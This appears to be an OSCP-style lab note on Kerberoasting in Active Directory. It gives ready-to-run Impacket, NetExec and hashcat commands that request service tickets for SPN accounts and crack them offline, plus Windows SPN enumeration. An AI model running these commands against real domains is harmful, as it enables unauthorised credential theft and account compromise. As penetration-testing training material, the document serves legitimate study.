# Kerberoasting

## Objective
Request service tickets for accounts with Service Principal Names (SPNs), then audit the ticket material offline for weak service-account passwords.

## Minimal theory
A TGS ticket is encrypted using key material associated with the service account. A domain user who can request the ticket may be able to take the returned material offline and attempt password recovery.

## Prerequisites
- Valid domain credentials.
- Domain Controller reachable on Kerberos.
- One or more SPN-bearing accounts.

## Enumeration and ticket request

**Kali / Linux, Impacket**
```bash
# Enumerate SPNs and request service tickets for the authenticated domain user.
impacket-GetUserSPNs '__DOMAIN_FQDN__/__USERNAME__:__PASSWORD__' -dc-ip __DC_IP__ -request -outputfile tgs.hashes
# Query SPN-bearing accounts without requesting tickets.
impacket-GetUserSPNs '__DOMAIN_FQDN__/__USERNAME__:__PASSWORD__' -dc-ip __DC_IP__
```

**Alternative: NetExec**
```bash
# Request Kerberoast material through LDAP using valid credentials.
nxc ldap __DC_IP__ -d '__DOMAIN_FQDN__' -u '__USERNAME__' -p '__PASSWORD__' --kerberoasting tgs.hashes
```

## Offline audit

```bash
# Audit Kerberos 5 TGS-REP etype 23 material with Hashcat.
hashcat -m 13100 tgs.hashes __WORDLIST__
# Display recovered passwords.
hashcat -m 13100 tgs.hashes --show
```

## Command breakdown
- `impacket-GetUserSPNs`: queries AD for accounts with SPNs and can request TGS tickets.
- `-request`: requests service tickets for discovered SPNs.
- `-outputfile`: saves returned ticket material.
- `-dc-ip`: selects the Domain Controller.
- `nxc ldap`: NetExec LDAP module.
- `--kerberoasting`: requests/saves Kerberoast material.
- `hashcat -m 13100`: mode for Kerberos 5 TGS-REP etype 23.
- `__USERNAME__` and `__PASSWORD__`: valid domain credentials. Avoid putting real secrets in shell history.

## Windows enumeration alternatives

**PowerShell, with the ActiveDirectory module**
```powershell
# Find user accounts that have an SPN set.
Get-ADUser -Filter {ServicePrincipalName -like "*"} -Properties ServicePrincipalName
```

**CMD.exe**
```cmd
REM List SPNs registered in the domain.
setspn.exe -Q */*
```

The PowerShell cmdlet and setspn query both help identify SPNs, but their output and filtering are not identical.

## Verification and troubleshooting
- A ticket hash being returned confirms a request was made; it does not mean the password is weak.
- **No entries**: no visible SPNs, insufficient LDAP visibility, or wrong domain/DC.
- **Clock skew**: synchronise the lab clock.
- **Hashcat rejects the line**: check the hash format and use the correct mode for the encryption type.
- **No crack**: use a suitable wordlist/rule set within the lab's permitted scope; a strong password may not be recoverable.

## OSCP notes
Prioritise enumeration of SPNs and account context. Note the service name, account name, group membership and privileges. Kerberoasting does not itself grant code execution or admin rights.

## References
- https://github.com/fortra/impacket
- https://hashcat.net/wiki/doku.php?id=example_hashes
- https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/setspn
